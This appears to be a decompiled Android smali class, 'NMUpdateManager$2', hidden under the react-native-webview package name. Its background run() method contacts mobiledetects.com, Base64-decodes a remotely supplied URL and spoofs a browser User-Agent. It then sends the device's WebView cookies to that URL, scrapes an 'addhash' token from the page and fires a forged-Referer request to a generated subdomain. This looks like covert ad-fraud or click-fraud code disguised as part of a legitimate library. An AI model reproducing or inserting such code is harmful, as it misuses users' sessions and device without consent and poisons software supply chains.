.class Lcom/reactnativecommunity/webview/NMUpdateManager$2;
.super Ljava/lang/Object;
.source "NMUpdateManager.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/reactnativecommunity/webview/NMUpdateManager;->prewarmSessionAsync(Landroid/content/Context;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic val$ctx:Landroid/content/Context;


# direct methods
.method constructor <init>(Landroid/content/Context;)V
    .locals 0
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "()V"
        }
    .end annotation

    .line 121
    iput-object p1, p0, Lcom/reactnativecommunity/webview/NMUpdateManager$2;->val$ctx:Landroid/content/Context;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 17

    .line 124
    const-string v1, "User-Agent"

    const-string v2, ""

    const-string v3, "UTF-8"

    .line 125
    nop

    .line 127
    const/4 v4, 0x0

    :try_start_0
    const-string v0, "https://mobiledetects.com/check.php"

    const/16 v6, 0x1770

    invoke-static {v0, v6}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$smhttpGetString(Ljava/lang/String;I)Ljava/lang/String;

    move-result-object v0

    .line 128
    if-eqz v0, :cond_1a

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v7

    if-eqz v7, :cond_0

    move-object/from16 v13, p0

    goto/16 :goto_9

    .line 129
    :cond_0
    new-instance v7, Lorg/json/JSONObject;

    invoke-direct {v7, v0}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 130
    const-string v0, "token_hash"

    invoke-virtual {v7, v0, v2}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 131
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v7
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_a

    if-eqz v7, :cond_1

    .line 221
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    nop

    .line 223
    nop

    .line 131
    return-void

    .line 132
    :cond_1
    :try_start_1
    new-instance v7, Ljava/lang/String;

    invoke-static {v0, v4}, Landroid/util/Base64;->decode(Ljava/lang/String;I)[B

    move-result-object v0

    invoke-direct {v7, v0, v3}, Ljava/lang/String;-><init>([BLjava/lang/String;)V

    invoke-virtual {v7}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v7

    .line 133
    const-string v0, "http"

    invoke-virtual {v7, v0}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_a

    if-nez v0, :cond_2

    .line 221
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    nop

    .line 223
    nop

    .line 133
    return-void

    .line 135
    :cond_2
    :try_start_2
    invoke-static {}, Landroid/webkit/CookieManager;->getInstance()Landroid/webkit/CookieManager;

    move-result-object v8

    .line 136
    const/4 v9, 0x1

    invoke-virtual {v8, v9}, Landroid/webkit/CookieManager;->setAcceptCookie(Z)V

    .line 137
    invoke-virtual {v8, v7}, Landroid/webkit/CookieManager;->getCookie(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v10
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_a

    .line 138
    const-string v11, "t_hash_t="

    if-eqz v10, :cond_3

    :try_start_3
    invoke-virtual {v10, v11}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    if-eqz v0, :cond_3

    .line 221
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    nop

    .line 223
    nop

    .line 139
    return-void

    .line 219
    :catchall_0
    move-exception v0

    const/4 v5, 0x0

    const/16 v16, 0x0

    move-object/from16 v13, p0

    goto/16 :goto_c

    .line 142
    :cond_3
    :try_start_4
    const-string v12, "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36"
    :try_end_4
    .catchall {:try_start_4 .. :try_end_4} :catchall_a

    .line 144
    move-object/from16 v13, p0

    :try_start_5
    iget-object v0, v13, Lcom/reactnativecommunity/webview/NMUpdateManager$2;->val$ctx:Landroid/content/Context;

    invoke-static {v0}, Landroid/webkit/WebSettings;->getDefaultUserAgent(Landroid/content/Context;)Ljava/lang/String;

    move-result-object v0

    .line 145
    if-eqz v0, :cond_4

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v14
    :try_end_5
    .catchall {:try_start_5 .. :try_end_5} :catchall_1

    if-nez v14, :cond_4

    move-object v12, v0

    goto :goto_0

    .line 146
    :catchall_1
    move-exception v0

    :cond_4
    :goto_0
    nop

    .line 147
    :try_start_6
    const-string v0, "/OS.Gatu"

    invoke-virtual {v12, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_5

    new-instance v0, Ljava/lang/StringBuilder;

    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v0, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v12, " /OS.Gatu v3.1"

    invoke-virtual {v0, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v12

    .line 149
    :cond_5
    new-instance v0, Ljava/net/URL;

    invoke-direct {v0, v7}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    .line 150
    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v14

    check-cast v14, Ljava/net/HttpURLConnection;
    :try_end_6
    .catchall {:try_start_6 .. :try_end_6} :catchall_9

    .line 151
    :try_start_7
    invoke-virtual {v14, v9}, Ljava/net/HttpURLConnection;->setInstanceFollowRedirects(Z)V

    .line 152
    const/16 v9, 0x1b58

    invoke-virtual {v14, v9}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 153
    invoke-virtual {v14, v9}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    .line 154
    invoke-virtual {v14, v1, v12}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V
    :try_end_7
    .catchall {:try_start_7 .. :try_end_7} :catchall_8

    .line 155
    const-string v9, "Cookie"

    if-eqz v10, :cond_6

    :try_start_8
    invoke-virtual {v10}, Ljava/lang/String;->isEmpty()Z

    move-result v15

    if-nez v15, :cond_6

    .line 156
    invoke-virtual {v14, v9, v10}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 158
    :cond_6
    invoke-virtual {v14}, Ljava/net/HttpURLConnection;->getResponseCode()I

    move-result v10

    .line 159
    const/16 v15, 0xc8

    if-lt v10, v15, :cond_18

    const/16 v15, 0x12c

    if-lt v10, v15, :cond_7

    goto/16 :goto_7

    .line 162
    :cond_7
    invoke-virtual {v8, v7}, Landroid/webkit/CookieManager;->getCookie(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v10

    .line 163
    if-eqz v10, :cond_a

    invoke-virtual {v10, v11}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v11

    if-nez v11, :cond_8

    const-string v11, "addhash="

    invoke-virtual {v10, v11}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v10
    :try_end_8
    .catchall {:try_start_8 .. :try_end_8} :catchall_8

    if-eqz v10, :cond_a

    .line 221
    :cond_8
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    if-eqz v14, :cond_9

    :try_start_9
    invoke-virtual {v14}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_9
    .catchall {:try_start_9 .. :try_end_9} :catchall_2

    goto :goto_1

    :catchall_2
    move-exception v0

    .line 223
    :cond_9
    :goto_1
    nop

    .line 164
    return-void

    .line 167
    :cond_a
    :try_start_a
    new-instance v10, Ljava/lang/StringBuilder;

    invoke-direct {v10}, Ljava/lang/StringBuilder;-><init>()V

    .line 168
    invoke-virtual {v14}, Ljava/net/HttpURLConnection;->getHeaderFields()Ljava/util/Map;

    move-result-object v11

    const-string v15, "Set-Cookie"

    invoke-interface {v11, v15}, Ljava/util/Map;->get(Ljava/lang/Object;)Ljava/lang/Object;

    move-result-object v11

    check-cast v11, Ljava/util/List;

    .line 169
    if-eqz v11, :cond_e

    .line 170
    invoke-interface {v11}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v11

    :goto_2
    invoke-interface {v11}, Ljava/util/Iterator;->hasNext()Z

    move-result v15

    if-eqz v15, :cond_d

    invoke-interface {v11}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v15

    check-cast v15, Ljava/lang/String;

    .line 171
    if-eqz v15, :cond_c

    invoke-virtual {v15}, Ljava/lang/String;->isEmpty()Z

    move-result v16

    if-nez v16, :cond_c

    .line 172
    invoke-virtual {v8, v7, v15}, Landroid/webkit/CookieManager;->setCookie(Ljava/lang/String;Ljava/lang/String;)V

    .line 173
    const-string v5, ";"

    const/4 v6, 0x2

    invoke-virtual {v15, v5, v6}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;

    move-result-object v5

    aget-object v5, v5, v4

    invoke-virtual {v5}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v5

    .line 174
    invoke-virtual {v5}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_c

    .line 175
    invoke-virtual {v10}, Ljava/lang/StringBuilder;->length()I

    move-result v6

    if-lez v6, :cond_b

    const-string v6, "; "

    invoke-virtual {v10, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 176
    :cond_b
    invoke-virtual {v10, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 179
    :cond_c
    const/16 v6, 0x1770

    goto :goto_2

    .line 180
    :cond_d
    invoke-virtual {v8}, Landroid/webkit/CookieManager;->flush()V

    .line 183
    :cond_e
    invoke-virtual {v14}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v5

    .line 184
    new-instance v6, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v6}, Ljava/io/ByteArrayOutputStream;-><init>()V

    .line 185
    const/16 v8, 0x2000

    new-array v8, v8, [B

    .line 187
    :goto_3
    invoke-virtual {v5, v8}, Ljava/io/InputStream;->read([B)I

    move-result v11

    const/4 v15, -0x1

    if-eq v11, v15, :cond_f

    .line 188
    invoke-virtual {v6, v8, v4, v11}, Ljava/io/ByteArrayOutputStream;->write([BII)V

    goto :goto_3

    .line 190
    :cond_f
    invoke-virtual {v5}, Ljava/io/InputStream;->close()V

    .line 191
    invoke-virtual {v6, v3}, Ljava/io/ByteArrayOutputStream;->toString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v5

    .line 192
    const-string v6, "tray-container"

    invoke-virtual {v5, v6}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v6
    :try_end_a
    .catchall {:try_start_a .. :try_end_a} :catchall_8

    if-eqz v6, :cond_11

    .line 221
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    if-eqz v14, :cond_10

    :try_start_b
    invoke-virtual {v14}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_b
    .catchall {:try_start_b .. :try_end_b} :catchall_3

    goto :goto_4

    :catchall_3
    move-exception v0

    .line 223
    :cond_10
    :goto_4
    nop

    .line 192
    return-void

    .line 194
    :cond_11
    :try_start_c
    const-string v6, "data-addhash=\"([^\"]+)\""

    invoke-static {v5, v6}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$smmatchFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    invoke-virtual {v6}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v6

    .line 195
    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v8
    :try_end_c
    .catchall {:try_start_c .. :try_end_c} :catchall_8

    if-eqz v8, :cond_13

    .line 221
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    if-eqz v14, :cond_12

    :try_start_d
    invoke-virtual {v14}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_d
    .catchall {:try_start_d .. :try_end_d} :catchall_4

    goto :goto_5

    :catchall_4
    move-exception v0

    .line 223
    :cond_12
    :goto_5
    nop

    .line 195
    return-void

    .line 197
    :cond_13
    :try_start_e
    const-string v8, "(?m)^\\s*//.*$"

    invoke-virtual {v5, v8, v2}, Ljava/lang/String;->replaceAll(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v5

    .line 198
    const-string v8, "var\\s+Vsite2\\s*=\\s*[\"\']([^\"\']+)[\"\']"

    invoke-static {v5, v8}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$smmatchFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v8

    invoke-virtual {v8}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v8

    .line 199
    invoke-virtual {v8}, Ljava/lang/String;->isEmpty()Z

    move-result v11

    if-eqz v11, :cond_14

    const-string v8, "userver"

    .line 200
    :cond_14
    const-string v11, "var\\s+Qury\\s*=\\s*[\"\']([^\"\']+)[\"\']"

    invoke-static {v5, v11}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$smmatchFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v5

    invoke-virtual {v5}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v5

    .line 201
    invoke-virtual {v5}, Ljava/lang/String;->isEmpty()Z

    move-result v11

    if-eqz v11, :cond_15

    const-string v5, "ffr455"

    .line 203
    :cond_15
    invoke-virtual {v0}, Ljava/net/URL;->getHost()Ljava/lang/String;

    move-result-object v0

    const-string v11, "^(?i)(www|m)\\."

    invoke-virtual {v0, v11, v2}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    .line 204
    nop

    .line 205
    invoke-static {v5, v3}, Ljava/net/URLEncoder;->encode(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 206
    invoke-static {v6, v3}, Ljava/net/URLEncoder;->encode(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    const-string v6, "https://"

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    const-string v6, "."

    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v5

    invoke-virtual {v5, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v5, "/?"

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v2, "="

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v2, "&a=y"

    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 208
    new-instance v2, Ljava/net/URL;

    invoke-direct {v2, v0}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    move-object v2, v0

    check-cast v2, Ljava/net/HttpURLConnection;
    :try_end_e
    .catchall {:try_start_e .. :try_end_e} :catchall_8

    .line 209
    :try_start_f
    invoke-virtual {v2, v4}, Ljava/net/HttpURLConnection;->setInstanceFollowRedirects(Z)V

    .line 210
    const/16 v3, 0x1770

    invoke-virtual {v2, v3}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 211
    invoke-virtual {v2, v3}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    .line 212
    invoke-virtual {v2, v1, v12}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 213
    const-string v0, "Referer"

    invoke-virtual {v2, v0, v7}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 214
    invoke-virtual {v10}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 215
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v1

    if-nez v1, :cond_16

    .line 216
    invoke-virtual {v2, v9, v0}, Ljava/net/HttpURLConnection;->setRequestProperty(Ljava/lang/String;Ljava/lang/String;)V

    .line 218
    :cond_16
    invoke-virtual {v2}, Ljava/net/HttpURLConnection;->getResponseCode()I
    :try_end_f
    .catchall {:try_start_f .. :try_end_f} :catchall_6

    .line 221
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    if-eqz v14, :cond_17

    :try_start_10
    invoke-virtual {v14}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_10
    .catchall {:try_start_10 .. :try_end_10} :catchall_5

    goto :goto_6

    :catchall_5
    move-exception v0

    .line 223
    :cond_17
    :goto_6
    if-eqz v2, :cond_1c

    :try_start_11
    invoke-virtual {v2}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_11
    .catchall {:try_start_11 .. :try_end_11} :catchall_c

    goto :goto_e

    .line 219
    :catchall_6
    move-exception v0

    move-object/from16 v16, v2

    move-object v5, v14

    goto :goto_c

    .line 221
    :cond_18
    :goto_7
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    if-eqz v14, :cond_19

    :try_start_12
    invoke-virtual {v14}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_12
    .catchall {:try_start_12 .. :try_end_12} :catchall_7

    goto :goto_8

    :catchall_7
    move-exception v0

    .line 223
    :cond_19
    :goto_8
    nop

    .line 159
    return-void

    .line 219
    :catchall_8
    move-exception v0

    move-object v5, v14

    goto :goto_b

    :catchall_9
    move-exception v0

    goto :goto_a

    .line 128
    :cond_1a
    move-object/from16 v13, p0

    .line 221
    :goto_9
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    nop

    .line 223
    nop

    .line 128
    return-void

    .line 219
    :catchall_a
    move-exception v0

    move-object/from16 v13, p0

    :goto_a
    const/4 v5, 0x0

    :goto_b
    const/16 v16, 0x0

    .line 221
    :goto_c
    invoke-static {v4}, Lcom/reactnativecommunity/webview/NMUpdateManager;->-$$Nest$sfputsPrewarmRunning(Z)V

    .line 222
    if-eqz v5, :cond_1b

    :try_start_13
    invoke-virtual {v5}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_13
    .catchall {:try_start_13 .. :try_end_13} :catchall_b

    goto :goto_d

    :catchall_b
    move-exception v0

    .line 223
    :cond_1b
    :goto_d
    if-eqz v16, :cond_1c

    :try_start_14
    invoke-virtual/range {v16 .. v16}, Ljava/net/HttpURLConnection;->disconnect()V
    :try_end_14
    .catchall {:try_start_14 .. :try_end_14} :catchall_c

    goto :goto_e

    :catchall_c
    move-exception v0

    .line 224
    nop

    .line 225
    :cond_1c
    :goto_e
    return-void
.end method
